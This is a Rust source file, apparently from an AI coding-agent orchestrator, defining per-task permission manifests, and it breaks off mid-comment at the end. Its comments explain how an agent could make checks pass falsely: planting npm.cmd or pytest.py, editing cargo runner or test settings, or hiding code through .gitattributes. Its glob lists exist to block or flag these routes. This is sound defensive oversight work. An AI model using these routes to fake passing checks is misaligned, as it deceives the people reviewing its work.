//! Per-task permission manifest (see docs/architecture.md section 6). Stored as YAML next to
//! the task's data so that what a task was allowed to do is reviewable afterwards.

use crate::controls::Controls;
pub use crate::pipeline::StageRef;
use serde::{Deserialize, Serialize};
use std::path::{Path, PathBuf};

pub const DEFAULT_MODEL: &str = "claude-opus-5-5";

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Manifest {
    pub task: String,
    /// Project this task belongs to (memory.rs).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub project: Option<String>,
    /// Agent role it was started with (roles.rs); already folded into the rules below.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub role: Option<String>,
    /// Model service id (see providers.rs); the gateway routes this task's model calls there.
    #[serde(default = "default_provider")]
    pub provider: String,
    #[serde(default = "default_model")]
    pub model: String,
    pub filesystem: Filesystem,
    #[serde(default)]
    pub network: Network,
    #[serde(default)]
    pub tools: Tools,
    #[serde(default)]
    pub limits: Limits,
    /// Project memory entries given to the agent at start (ids, see memory.rs).
    #[serde(default)]
    pub memory: Vec<String>,
    /// Fixed commands the agent may run as tools without asking; the core runs them.
    #[serde(default)]
    pub checks: Vec<Check>,
    /// Plan phase whose rules were folded in (plan.rs), and the work item the task is on.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub phase: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub item: Option<String>,
    /// The phase's rules as they were when the task started (later edits don't apply).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub phase_rules: Option<crate::plan::PhaseRules>,
    /// The pipeline stage this task is (pipeline.rs); set by the core only, never by a request.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub stage: Option<StageRef>,
    /// The agent runtime the task runs on and how it reaches its model (docs/runtime-spec.md §8.3), as the core resolved
    /// them; set by the core only. None in a manifest written before the runtime step: Claude Code in gateway mode.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub runtime: Option<crate::runtimes::Choice>,
    /// Effort, thinking, fast mode and ultracode as the task started (controls.rs `resolve`).
    #[serde(default, skip_serializing_if = "Controls::is_default")]
    pub controls: Controls,
    /// Step 6 (docs/anti-laziness-spec.md D15): scaffold mode as the task started: stub rules only advise. The task's switch
    /// (`set_scaffold`) changes it for the stops that follow.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub scaffold: bool,
    /// Step 6 (docs/anti-laziness-spec.md §4.9): the strictness frozen at the task's start (its level, why, its key and the
    /// knobs it sets); set by the core only. `within` does not read it: a level only adds persistence. None in a manifest
    /// written before M6.4.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub evidence: Option<crate::evidence::Strictness>,
}

/// A command defined by the user and offered to the agent as a tool ("命令即工具"). The
/// agent only picks which one to run; it cannot change the command line.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct Check {
    /// [a-z0-9][a-z0-9-]{0,31}
    pub id: String,
    pub name: String,
    /// Runs through cmd.exe in the worktree.
    pub command: String,
    #[serde(default = "default_timeout")]
    pub timeout_s: u32,
}

impl Check {
    pub fn validate(&self) -> Result<(), String> {
        let id_ok = (1..=32).contains(&self.id.len())
            && self.id.bytes().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
            && !self.id.starts_with('-');
        if !id_ok {
            return Err(format!("检查的标识「{}」只能用小写字母、数字和 -，最长 32 个字符", self.id));
        }
        let name = self.name.trim();
        if name.is_empty() || name.chars().count() > 40 || name.chars().any(char::is_control) {
            return Err("检查的名称需要 1 到 40 个字符".into());
        }
        let cmd = self.command.trim();
        if cmd.is_empty() || cmd.len() > 400 || cmd.chars().any(char::is_control) {
            return Err(format!("检查「{}」的命令需要 1 到 400 个字符，且只能有一行", self.id));
        }
        if !(5..=3600).contains(&self.timeout_s) {
            return Err("检查的超时需要在 5 秒到 1 小时之间".into());
        }
        Ok(())
    }
}

/// What happens to a shell command that is not on the allow list.
#[derive(Debug, Clone, Copy, Default, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum ShellMode {
    #[default]
    Ask,
    /// Refused outright (read-only roles: a shell can write files).
    Deny,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Filesystem {
    pub worktree: PathBuf,
    /// Glob patterns relative to the worktree; writing to them always needs approval.
    #[serde(default = "default_protected")]
    pub protected_paths: Vec<String>,
    /// When not empty, the agent may only write paths matching these globs.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub writable: Vec<String>,
    /// Never written, whatever `writable`, approval or auto-edit say (pipeline stages: .git,
    /// ignore files, folders setup filled, another role's files). Checked before both.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub deny: Vec<String>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct Network {
    /// Host names (suffix match) reachable through the egress proxy, HTTPS (443) only.
    #[serde(default)]
    pub allow: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Tools {
    /// Edits inside the worktree (outside protected paths) are allowed without asking.
    #[serde(default = "yes")]
    pub auto_edit: bool,
    /// Shell commands allowed without asking (exact command or command + plain arguments).
    #[serde(default = "default_commands")]
    pub allow_commands: Vec<String>,
    /// WebFetch / WebSearch. Off by default: fetched pages are the main prompt-injection source.
    #[serde(default)]
    pub web: bool,
    /// No file writes at all (planner, reviewer, researcher roles).
    #[serde(default)]
    pub read_only: bool,
    #[serde(default)]
    pub shell: ShellMode,
    /// Pipeline stage nobody is watching: what would ask the user is refused instead.
    #[serde(default)]
    pub unattended: bool,
    /// The stage started from web-derived input: what would ask is refused (web tools excepted).
    #[serde(default)]
    pub tainted: bool,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct Limits {
    pub max_spend_usd: Option<f64>,
    pub max_turns: Option<u32>,
}

fn default_model() -> String { DEFAULT_MODEL.into() }
fn default_provider() -> String { crate::providers::ANTHROPIC.into() }
fn yes() -> bool { true }
fn default_timeout() -> u32 { 600 }
/// `.git` itself is listed because in a linked worktree it is a file (`.git/**` does not match
/// it); `.gitattributes` at any depth, because an attributes file assigns diff, merge and
/// filter drivers and can mark code `-diff`, hiding it from the diff the user reviews.
/// A `.git` at any depth too (AC-1): a repository skeleton written into a folder (an empty
/// submodule folder, any folder) brings its own config and hooks, which a listed `git status`
/// would run. And every file Windows runs as a program (`EXECUTABLE_GLOBS`). And the agent runtimes' own files: every
/// loaded registry entry's `protected_paths` and `scratch_paths` (docs/runtime-spec.md D23, §4.2; `runtimes::protected`),
/// so a task on one runtime cannot rewrite another's configuration, and only a runtime writes its scratch files.
pub fn default_protected() -> Vec<String> {
    let mut out: Vec<String> = GENERIC_PROTECTED.iter().chain(EXECUTABLE_GLOBS).chain(TOOL_CONFIG_GLOBS).map(|s| s.to_string()).collect();
    for g in crate::runtimes::protected() {
        if !out.contains(&g) {
            out.push(g);
        }
    }
    out
}

/// The protected globs of every task that belong to no agent runtime (`default_protected`).
pub const GENERIC_PROTECTED: &[&str] = &[".git", ".git/**", "**/.git", "**/.git/**", ".gitmodules", ".gitattributes", "**/.gitattributes", ".github/workflows/**", ".vscode/**", "package.json", ".npmrc", ".env*"];

/// A host name a task's allowlist may hold (a network allow entry, a runtime's own-login or side hosts): a domain, never
/// an IP address, a wildcard or localhost. `h` as written; the caller compares the lower-case form without a final dot.
pub fn host_ok(h: &str) -> bool {
    let h = h.trim().trim_end_matches('.').to_ascii_lowercase();
    h.len() <= 253
        && h.contains('.')
        && h.chars().all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-')
        && !h.split('.').all(|p| p.chars().all(|c| c.is_ascii_digit()))
        && h != "localhost"
        && !h.ends_with(".localhost")
}

/// Files Windows runs as programs by name (GP-01): a planted `npm.cmd`, or a `jest.cmd` in a
/// folder a script puts on PATH (`node_modules/.bin`), would run in place of the real program
/// and decide what a check reports. Writing one asks, and a stage nobody watches is refused it;
/// one in a patch needs its own tick. `.ps1` too: PowerShell looks it up before `.cmd`.
pub const EXECUTABLE_GLOBS: &[&str] = &["**/*.cmd", "**/*.bat", "**/*.com", "**/*.exe", "**/*.ps1"];

/// Tool configuration that decides which program a check's command really runs (GP-01): cargo's
/// `runner` (`cargo test` then runs whatever it names and reports its exit code), a toolchain
/// path, npm's `script-shell`, yarn's `yarnPath`, pnpm's hooks, MSBuild's Directory.Build files,
/// and the Maven and Gradle wrappers. Changing one changes what "the checks passed" means as
/// surely as editing the tests: protected for every task (asks; refused to a stage nobody
/// watches), a patch flag, and denied to the implementer of a run with a tester.
pub const TOOL_CONFIG_GLOBS: &[&str] = &[
    "**/.cargo/config", "**/.cargo/config.toml", "**/rust-toolchain", "**/rust-toolchain.toml", "**/.npmrc", "**/.yarnrc", "**/.yarnrc.yml",
    "**/.pnpmfile.cjs", "**/Directory.Build.props", "**/Directory.Build.targets", "**/Directory.Build.rsp", "**/.mvn/**", "**/gradle/wrapper/**",
];

/// Build and test configuration (GP-01): files that decide what a build compiles or what a test
/// run runs, without being code or tests themselves. A check passes when its program exits 0,
/// and a change to one of these can make it exit 0 with the tests not run: `autotests = false`
/// in a Cargo.toml drops a tester's tests, a `build.rs` runs during `cargo test` and can write
/// anywhere, a `conftest.py` or a `jest.config.*` picks and hooks the tests, a `go.work` swaps
/// the code that is built, a dependency the setup installs can be a test runner plugin. A change
/// to one anywhere in the tree is flagged in the patch (`worktree::BUILD_CONFIG_REASON`), so it
/// needs its own tick before Apply. Not protected: implementers edit Cargo.toml and package.json
/// all the time (the top `package.json` stays protected by `default_protected`). Every
/// `roles::TEST_CONFIG_GLOBS` entry is here too (a test holds it), so a test runner's settings are
/// flagged whoever may write them. Names compare as Windows compares them (`Makefile` is also
/// `makefile`).
pub const BUILD_CONFIG_GLOBS: &[&str] = &[
    // Rust
    "**/Cargo.toml", "**/build.rs",
    // Python: build and test settings (pytest's hidden `.pytest.ini` and the TOML files newer
    // pytest reads among them), and the linters and type checkers a check runs (A4-5)
    "**/setup.py", "**/setup.cfg", "**/pyproject.toml", "**/tox.ini", "**/noxfile.py", "**/pytest.ini", "**/.pytest.ini", "**/pytest.toml",
    "**/.pytest.toml", "**/conftest.py", "**/.coveragerc", "**/requirements*.txt", "**/Pipfile", "**/ruff.toml", "**/.ruff.toml", "**/mypy.ini",
    "**/.mypy.ini", "**/.flake8", "**/pyrightconfig.json",
    // Make and CMake
    "**/Makefile", "**/GNUmakefile", "**/*.mk", "**/CMakeLists.txt", "**/*.cmake",
    // Java and Kotlin: Maven and Gradle
    "**/pom.xml", "**/build.gradle", "**/build.gradle.kts", "**/settings.gradle", "**/settings.gradle.kts", "**/gradle.properties",
    // .NET: project files, the solutions that list them (`dotnet test App.sln` runs the test
    // projects a solution names), the files MSBuild imports, the SDK pin, package sources, test
    // settings
    "**/*.csproj", "**/*.fsproj", "**/*.vbproj", "**/*.sln", "**/*.slnx", "**/*.props", "**/*.targets", "**/global.json", "**/NuGet.config",
    "**/*.runsettings",
    // Go
    "**/go.mod", "**/go.work",
    // JavaScript and TypeScript: package manifests, bundler and test runner settings, Yarn's own
    // releases and plugins, the Plug'n'Play loaders, Bun's and Deno's settings, what a type check
    // compiles (`tsc -p tsconfig.json` checks only the files it names, A4-5), and the linters'
    // and formatters' settings and ignore files a lint check reads
    "**/package.json", "**/vite.config.*", "**/vitest.config.*", "**/vitest.workspace.*", "**/jest.config.*", "**/babel.config.*", "**/.babelrc",
    "**/.babelrc.*", "**/playwright.config.*", "**/cypress.config.*", "**/karma.conf.*", "**/.mocharc*", "**/ava.config.*", "**/.nycrc*",
    "**/.yarn/releases/**", "**/.yarn/plugins/**", "**/.pnp.cjs", "**/.pnp.loader.mjs", "**/bunfig.toml", "**/deno.json", "**/deno.jsonc",
    "**/tsconfig*.json", "**/jsconfig.json", "**/eslint.config.*", "**/.eslintrc*", "**/.eslintignore", "**/prettier.config.*", "**/.prettierrc*",
    "**/.prettierignore",
];

/// The Python standard library's top-level module names, from Python 3.14.11 on Windows
/// (`sys.stdlib_module_names`, 297 names). Where a check runs Python, a file of one of these
/// names is imported in place of the library's own module, by the check's code or by the test
/// runner it starts (`python -m unittest` imports `difflib`), and can end the run with exit 0
/// (GP-01): the patch flags it (`worktree::PYTHON_SHADOW_REASON`). Names a later Python adds go
/// here.
pub const PYTHON_STDLIB_MODULES: &[&str] = &[
    "__future__", "_abc", "_aix_support", "_android_support", "_apple_support", "_ast", "_ast_unparse", "_asyncio", "_bisect", "_blake2", "_bz2",
    "_codecs", "_codecs_cn", "_codecs_hk", "_codecs_iso2022", "_codecs_jp", "_codecs_kr", "_codecs_tw", "_collections", "_collections_abc",
    "_colorize", "_compat_pickle", "_contextvars", "_csv", "_ctypes", "_curses", "_curses_panel", "_datetime", "_dbm", "_decimal", "_elementtree",
    "_frozen_importlib", "_frozen_importlib_external", "_functools", "_gdbm", "_hashlib", "_heapq", "_hmac", "_imp", "_interpchannels",
    "_interpqueues", "_interpreters", "_io", "_ios_support", "_json", "_locale", "_lsprof", "_lzma", "_markupbase", "_md5", "_multibytecodec",
    "_multiprocessing", "_opcode", "_opcode_metadata", "_operator", "_osx_support", "_overlapped", "_pickle", "_posixshmem", "_posixsubprocess",
    "_py_abc", "_py_warnings", "_pydatetime", "_pydecimal", "_pyio", "_pylong", "_pyrepl", "_queue", "_random", "_remote_debugging", "_scproxy",
    "_sha1", "_sha2", "_sha3", "_signal", "_sitebuiltins", "_socket", "_sqlite3", "_sre", "_ssl", "_stat", "_statistics", "_string", "_strptime",
    "_struct", "_suggestions", "_symtable", "_sysconfig", "_thread", "_threading_local", "_tkinter", "_tokenize", "_tracemalloc", "_types", "_typing",
    "_uuid", "_warnings", "_weakref", "_weakrefset", "_winapi", "_wmi", "_zoneinfo", "_zstd", "abc", "annotationlib", "antigravity", "argparse",
    "array", "ast", "asyncio", "atexit", "base64", "bdb", "binascii", "bisect", "builtins", "bz2", "cProfile", "calendar", "cmath", "cmd", "code",
    "codecs", "codeop", "collections", "colorsys", "compileall", "compression", "concurrent", "configparser", "contextlib", "contextvars", "copy",
    "copyreg", "csv", "ctypes", "curses", "dataclasses", "datetime", "dbm", "decimal", "difflib", "dis", "doctest", "email", "encodings", "ensurepip",
    "enum", "errno", "faulthandler", "fcntl", "filecmp", "fileinput", "fnmatch", "fractions", "ftplib", "functools", "gc", "genericpath", "getopt",
    "getpass", "gettext", "glob", "graphlib", "grp", "gzip", "hashlib", "heapq", "hmac", "html", "http", "idlelib", "imaplib", "importlib", "inspect",
    "io", "ipaddress", "itertools", "json", "keyword", "linecache", "locale", "logging", "lzma", "mailbox", "marshal", "math", "mimetypes", "mmap",
    "modulefinder", "msvcrt", "multiprocessing", "netrc", "nt", "ntpath", "nturl2path", "numbers", "opcode", "operator", "optparse", "os", "pathlib",
    "pdb", "pickle", "pickletools", "pkgutil", "platform", "plistlib", "poplib", "posix", "posixpath", "pprint", "profile", "pstats", "pty", "pwd",
    "py_compile", "pyclbr", "pydoc", "pydoc_data", "pyexpat", "queue", "quopri", "random", "re", "readline", "reprlib", "resource", "rlcompleter",
    "runpy", "sched", "secrets", "select", "selectors", "shelve", "shlex", "shutil", "signal", "site", "smtplib", "socket", "socketserver", "sqlite3",
    "sre_compile", "sre_constants", "sre_parse", "ssl", "stat", "statistics", "string", "stringprep", "struct", "subprocess", "symtable", "sys",
    "sysconfig", "syslog", "tabnanny", "tarfile", "tempfile", "termios", "textwrap", "this", "threading", "time", "timeit", "tkinter", "token",
    "tokenize", "tomllib", "trace", "traceback", "tracemalloc", "tty", "turtle", "turtledemo", "types", "typing", "unicodedata", "unittest", "urllib",
    "uuid", "venv", "warnings", "wave", "weakref", "webbrowser", "winreg", "winsound", "wsgiref", "xml", "xmlrpc", "zipapp", "zipfile", "zipimport",
    "zlib", "zoneinfo",
];

/// The endings of the files Python 3.14 on Windows imports a module from (`importlib.machinery`):
/// source (`.py`, `.pyw`), byte code (`.pyc`) and extension modules (`.pyd`, also with a tag
/// before it: `re.cp314-win_amd64.pyd`). Compared as written: Python's import tells case apart,
/// also on Windows.
pub const PYTHON_MODULE_SUFFIXES: &[&str] = &[".py", ".pyw", ".pyc", ".pyd"];

/// Words that start Python, so that a `-m` in the options after them names a module: the
/// interpreter by its usual names and the Windows launcher (`py -3 -m pytest`), and the two
/// runners that start a module the same way (`coverage run -m pytest`, `uv run -m pytest`).
/// Matched against a word's file name without `.exe`, case aside; `python3.N` and any
/// `python*.exe` (a path to an interpreter) count too, and each of these names with the
/// free-threaded build's ending (`PYTHON_FREE_THREADED_SUFFIX`: `python3.14t`, `python3t`). A `-m`
/// anywhere else is not a module: `pytest -m integration` picks tests by their marker (R-9).
pub const PYTHON_LAUNCHERS: &[&[&str]] = &[&["python"], &["python3"], &["pythonw"], &["py"], &["pyw"], &["coverage", "run"], &["uv", "run"]];

/// The ending the free-threaded build of Python adds to its interpreter's names (`python3.14t`,
/// `python3t`): such a name starts Python as the name without it does (A4-6).
pub const PYTHON_FREE_THREADED_SUFFIX: &str = "t";

/// Modules a module started with `-m` imports as it starts, beside the standard library's, by the
/// module that imports them (A4-6). Where a check runs `-m pytest`, a file named like one of them
/// in the folder the check runs in is imported in its place, as one named like pytest itself
/// would be: the patch flags it (`worktree::PYTHON_SHADOW_REASON`). pytest's own here: `pluggy`
/// (its plugin system) and `iniconfig` (its ini reader), which `_pytest.config` imports when pytest
/// starts. Other packages a runner imports, its plugins among them, are not listed: a file named
/// like one of them is not flagged. Add a runner, or a module, here.
pub const PYTHON_RUNNER_IMPORTS: &[(&str, &[&str])] = &[("pytest", &["pluggy", "iniconfig"])];

/// Python's one-letter options that take a value (`-X dev`, `-W error`), in the same word or the
/// next: the value is not an option and does not end the search for `-m`.
pub const PYTHON_VALUE_OPTIONS: &[char] = &['X', 'W'];

/// How a cmd.exe command moves the rest of its line (`CHANGE_DIR_WORDS`).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum DirMove {
    /// To the folder named after the word (`cd backend`, `cd /d backend`).
    Change,
    /// The same, remembering where it was (`pushd backend`).
    Push,
    /// Back to where the last `Push` was (`popd`).
    Pop,
}

/// cmd.exe's commands that move the rest of a command line to another folder (`cd backend && …`,
/// `cd /d backend && …`, `pushd backend && … & popd`).
pub const CHANGE_DIR_WORDS: &[(&str, DirMove)] = &[("cd", DirMove::Change), ("chdir", DirMove::Change), ("pushd", DirMove::Push), ("popd", DirMove::Pop)];

/// The characters that end one command of a cmd.exe line and start the next, outside quotes: `&`
/// and `&&`, `|` and `||`, and the parentheses of a block (a folder changed inside one stays
/// changed after it).
pub const CMD_SEPARATORS: &[char] = &['&', '|', '(', ')'];

/// What a project's checks and setup command decide about the files that pick what they run
/// (GP-01).
#[derive(Debug, Clone, Default, PartialEq)]
pub struct CommandFacts {
    /// Protected and flagged: what would run in place of each module a command starts with
    /// `-m`, in the folder that command runs in (`module_globs`).
    pub module_globs: Vec<String>,
    /// The folders the commands run in, relative to the tree's top and `/`-separated: the top
    /// itself ("") first, then each folder a command changes into before running.
    pub dirs: Vec<String>,
    /// The modules the commands start with `-m`, and their `_`-named twins (`pytest`, `_pytest`).
    pub modules: Vec<String>,
}

/// What the commands decide (`CommandFacts`). For each module a command starts with `-m` after a
/// Python launcher (`PYTHON_LAUNCHERS`): its own files and folder, and those of its `_`-named
/// internals (`_pytest`), in the folder the command runs in. Python takes a module from that
/// folder before anywhere else, so a `pytest.py` written there runs instead of pytest and decides
/// the exit code: protected and flagged like `TOOL_CONFIG_GLOBS`.
pub fn command_facts<'a>(commands: impl IntoIterator<Item = &'a str>) -> CommandFacts {
    fn add(list: &mut Vec<String>, item: String) {
        if !list.contains(&item) {
            list.push(item);
        }
    }
    let mut out = CommandFacts { dirs: vec![String::new()], ..CommandFacts::default() };
    for line in commands {
        // A command that runs outside the tree, or somewhere the line does not say, adds nothing.
        for (dir, words) in commands_in(line).into_iter().filter_map(|(d, w)| Some((d?, w))) {
            add(&mut out.dirs, dir.clone());
            let at = if dir.is_empty() { String::new() } else { format!("{dir}/") };
            for module in python_modules(&words) {
                let top = module.split('.').next().unwrap_or("");
                let ident = !top.is_empty() && !top.starts_with(|c: char| c.is_ascii_digit()) && top.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
                if !ident {
                    continue;
                }
                for g in [format!("{at}{top}.*"), format!("{at}{top}/**"), format!("{at}_{top}.*"), format!("{at}_{top}/**")] {
                    add(&mut out.module_globs, g);
                }
                add(&mut out.modules, top.to_string());
                add(&mut out.modules, format!("_{top}"));
            }
        }
    }
    out
}

/// A program that runs a script its command line names (step 6 §4.3: the scripts a check runs are test configuration),
/// as `evidence-rules.json` `check_scripts` lists them. `words`: the program's file name (without `.exe` or `.cmd`, case
/// aside), then any words that must follow it (`deno run`). The script is the word after `script_option` when it has one
/// (`pwsh -File`), else the first word that is no option and no option's value (`value_options` take theirs in the next
/// word); an option of `no_script` means the line names no script (`node -e`, `python -m`).
#[derive(Debug, Clone, PartialEq, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
pub struct ScriptLauncher {
    pub words: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub script_option: Option<String>,
    #[serde(default)]
    pub value_options: Vec<String>,
    #[serde(default)]
    pub no_script: Vec<String>,
}

/// The scripts the commands run, relative to the tree's top and `/`-separated, in the folder each command runs in: the
/// one a launcher runs (`ScriptLauncher`), and a program named by its path (`scripts\check.cmd`, `./run-tests.sh`). A
/// command that runs outside the tree, or somewhere the line does not say, and a script named by an absolute path or
/// outside the tree add nothing.
pub fn check_scripts<'a>(commands: impl IntoIterator<Item = &'a str>, launchers: &[ScriptLauncher]) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for line in commands {
        for (dir, words) in commands_in(line).into_iter().filter_map(|(d, w)| Some((d?, w))) {
            let at: Vec<String> = dir.split('/').filter(|p| !p.is_empty()).map(str::to_string).collect();
            let program = words[0].contains(['/', '\\']).then(|| words[0].clone());
            for script in program.into_iter().chain(launchers.iter().filter_map(|l| script_of(&words, l))) {
                if let Some(p) = moved(Some(at.clone()), &script).map(|parts| parts.join("/")).filter(|p| !p.is_empty()) {
                    if !out.contains(&p) {
                        out.push(p);
                    }
                }
            }
        }
    }
    out
}

/// The script one command runs through `l`, as written.
fn script_of(words: &[String], l: &ScriptLauncher) -> Option<String> {
    let file = words[0].rsplit(['\\', '/']).next().unwrap_or_default().to_ascii_lowercase();
    let name = file.strip_suffix(".exe").or_else(|| file.strip_suffix(".cmd")).unwrap_or(&file);
    let (program, after) = l.words.split_first()?;
    let follows = after.iter().enumerate().all(|(k, w)| words.get(1 + k).is_some_and(|x| x.eq_ignore_ascii_case(w)));
    if !name.eq_ignore_ascii_case(program) || !follows {
        return None;
    }
    let rest = &words[l.words.len()..];
    let mut i = 0;
    while let Some(w) = rest.get(i) {
        if l.no_script.iter().any(|o| o.eq_ignore_ascii_case(w)) {
            return None;
        }
        match &l.script_option {
            Some(opt) if w.eq_ignore_ascii_case(opt) => return rest.get(i + 1).cloned(),
            Some(_) => i += 1,
            None if l.value_options.iter().any(|o| o == w) => i += 2,
            None if w.starts_with('-') => i += 1,
            None => return Some(w.clone()),
        }
    }
    None
}

/// `command_facts` of a project's checks and setup command.
pub fn project_command_facts(checks: &[Check], setup: Option<&str>) -> CommandFacts {
    command_facts(checks.iter().map(|c| c.command.as_str()).chain(setup))
}

/// What would run in place of a Python module that a check or setup starts with `-m`
/// (`CommandFacts::module_globs`).
pub fn module_globs<'a>(commands: impl IntoIterator<Item = &'a str>) -> Vec<String> {
    command_facts(commands).module_globs
}

/// `module_globs` of a project's checks and setup command.
pub fn project_module_globs(checks: &[Check], setup: Option<&str>) -> Vec<String> {
    module_globs(checks.iter().map(|c| c.command.as_str()).chain(setup))
}

/// The commands of a cmd.exe line, split at `CMD_SEPARATORS` outside quotes, each as its words
/// with the quotes taken off (and the `@` that hides a command's echo).
fn cmd_words(line: &str) -> Vec<Vec<String>> {
    let (mut out, mut words, mut word) = (Vec::new(), Vec::new(), String::new());
    let (mut quoted, mut started) = (false, false);
    for c in line.chars() {
        if c == '"' {
            quoted = !quoted;
            started = true;
        } else if !quoted && (c.is_whitespace() || CMD_SEPARATORS.contains(&c)) {
            if started {
                words.push(std::mem::take(&mut word));
                started = false;
            }
            if CMD_SEPARATORS.contains(&c) && !words.is_empty() {
                out.push(std::mem::take(&mut words));
            }
        } else if !(c == '@' && !started && words.is_empty()) {
            word.push(c);
            started = true;
        }
    }
    if started {
        words.push(word);
    }
    if !words.is_empty() {
        out.push(words);
    }
    out
}

/// The commands of a cmd.exe line, each with the folder it runs in, relative to where the line
/// starts (`/`-separated, "" for there). None once the line moved somewhere its words do not
/// place inside the tree: a drive or a path from a drive's root, a variable, above the top.
fn commands_in(line: &str) -> Vec<(Option<String>, Vec<String>)> {
    let mut out = Vec::new();
    let mut dir: Option<Vec<String>> = Some(Vec::new());
    let mut pushed: Vec<Option<Vec<String>>> = Vec::new();
    for words in cmd_words(line) {
        out.push((dir.as_ref().map(|d| d.join("/")), words.clone()));
        let first = words[0].to_ascii_lowercase();
        // cmd.exe also takes the folder written right after the word (`cd..`, `cd\x`).
        let Some((word, how)) = CHANGE_DIR_WORDS.iter().find(|(w, _)| first.strip_prefix(*w).is_some_and(|rest| rest.is_empty() || rest.starts_with(['.', '\\', '/']))) else {
            continue;
        };
        if *how == DirMove::Pop {
            if let Some(back) = pushed.pop() {
                dir = back;
            }
            continue;
        }
        let glued = &words[0][word.len()..];
        // `cd` takes the rest of the line as the folder, blanks and all; `/d` also changes the drive.
        let target = if glued.is_empty() { words[1..].iter().filter(|w| !w.eq_ignore_ascii_case("/d")).cloned().collect::<Vec<_>>().join(" ") } else { glued.to_string() };
        if target.is_empty() {
            continue; // `cd` alone says where it is
        }
        if *how == DirMove::Push {
            pushed.push(dir.clone());
        }
        dir = moved(dir, &target);
    }
    out
}

/// `dir` after a move to `to`; None for a place outside the tree or not known from the words.
fn moved(dir: Option<Vec<String>>, to: &str) -> Option<Vec<String>> {
    let mut dir = dir?;
    if to.contains([':', '%']) || to.starts_with(['\\', '/']) {
        return None;
    }
    for part in to.split(['\\', '/']) {
        match part {
            "" | "." => {}
            ".." => {
                dir.pop()?;
            }
            name => dir.push(name.to_string()),
        }
    }
    Some(dir)
}

/// The modules a command starts with `-m` in the options right after a Python launcher
/// (`PYTHON_LAUNCHERS`): `python -m pytest`, `py -3 -mpytest`, `python -B -m pytest`, and both of
/// `python -m coverage run -m pytest`. The options are read as Python reads them, one letter at a
/// time (`-Bm pytest`); py's version choice (`-3`, `-3.12`, `-V:3.12`) is skipped. The search ends
/// at the first word that is not an option, which is the script a launcher runs (so
/// `python manage.py test -m x` starts no module), and at `-c`. An option of another kind that
/// takes its value in the next word ends it too (`uv run --python 3.12 -m pytest` is not read).
fn python_modules(words: &[String]) -> Vec<String> {
    let mut out = Vec::new();
    for i in 0..words.len() {
        let Some(n) = launcher_at(words, i) else { continue };
        let args = &words[i + n..];
        let mut k = 0;
        'options: while let Some(w) = args.get(k) {
            k += 1;
            if w.starts_with("--") {
                continue;
            }
            let Some(opts) = w.strip_prefix('-').filter(|o| !o.is_empty()) else { break };
            if opts.starts_with(|c: char| c.is_ascii_digit()) || opts.starts_with("V:") {
                continue;
            }
            for (at, c) in opts.char_indices() {
                let rest = &opts[at + c.len_utf8()..];
                if c == 'm' {
                    match (rest.is_empty(), args.get(k)) {
                        (false, _) => out.push(rest.to_string()),
                        (true, Some(next)) => out.push(next.clone()),
                        (true, None) => {}
                    }
                    break 'options;
                }
                if c == 'c' {
                    break 'options;
                }
                if PYTHON_VALUE_OPTIONS.contains(&c) {
                    if rest.is_empty() {
                        k += 1;
                    }
                    break;
                }
            }
        }
    }
    out
}

/// How many words of a `PYTHON_LAUNCHERS` entry start at `words[i]`, if one does.
fn launcher_at(words: &[String], i: usize) -> Option<usize> {
    let file = words[i].rsplit(['\\', '/']).next().unwrap_or("").to_ascii_lowercase();
    let (name, exe) = match file.strip_suffix(".exe") {
        Some(name) => (name, true),
        None => (file.as_str(), false),
    };
    // The free-threaded build's names are the usual ones with its ending.
    let name = name.strip_suffix(PYTHON_FREE_THREADED_SUFFIX).filter(|n| n.starts_with("python")).unwrap_or(name);
    let numbered = name.strip_prefix("python3.").is_some_and(|v| !v.is_empty() && v.bytes().all(|b| b.is_ascii_digit()));
    if numbered || (exe && name.starts_with("python")) {
        return Some(1);
    }
    PYTHON_LAUNCHERS
        .iter()
        .find(|l| l[0] == name && l[1..].iter().enumerate().all(|(k, w)| words.get(i + 1 + k).is_some_and(|x| x.eq_ignore_ascii_case(w))))
        .map(|l| l.len())
}

pub fn default_commands() -> Vec<String> {
    ["git status", "git diff --stat", "git log --oneline", "npm test", "cargo check", "cargo test"]
        .iter().map(|s| s.to_string()).collect()
}
pub fn default_hosts() -> Vec<String> {
    ["registry.npmjs.org", "github.com", "codeload.github.com", "pypi.org", "files.pythonhosted.org", "crates.io", "static.crates.io", "index.crates.io"]
        .iter().map(|s| s.to_string()).collect()
}
/// Denied to every pipeline stage: the worktree's link to its repository, a repository made in
/// any folder below it (AC-1), and the files that decide what git shows (an ignore rule hides a
/// file from the snapshot the user reviews).
pub fn run_deny() -> Vec<String> {
    [".git", ".git/**", "**/.git", "**/.git/**", "**/.gitignore", "**/.gitattributes", ".gitmodules"].iter().map(|s| s.to_string()).collect()
}

impl Default for Tools {
    fn default() -> Self {
        Self { auto_edit: true, allow_commands: default_commands(), web: false, read_only: false, shell: ShellMode::Ask, unattended: false, tainted: false }
    }
}

impl Manifest {
    pub fn to_yaml(&self) -> String {
        serde_yaml::to_string(self).unwrap_or_default()
    }

    /// Rejects manifests that would hand the agent too much: the worktree must be a real,
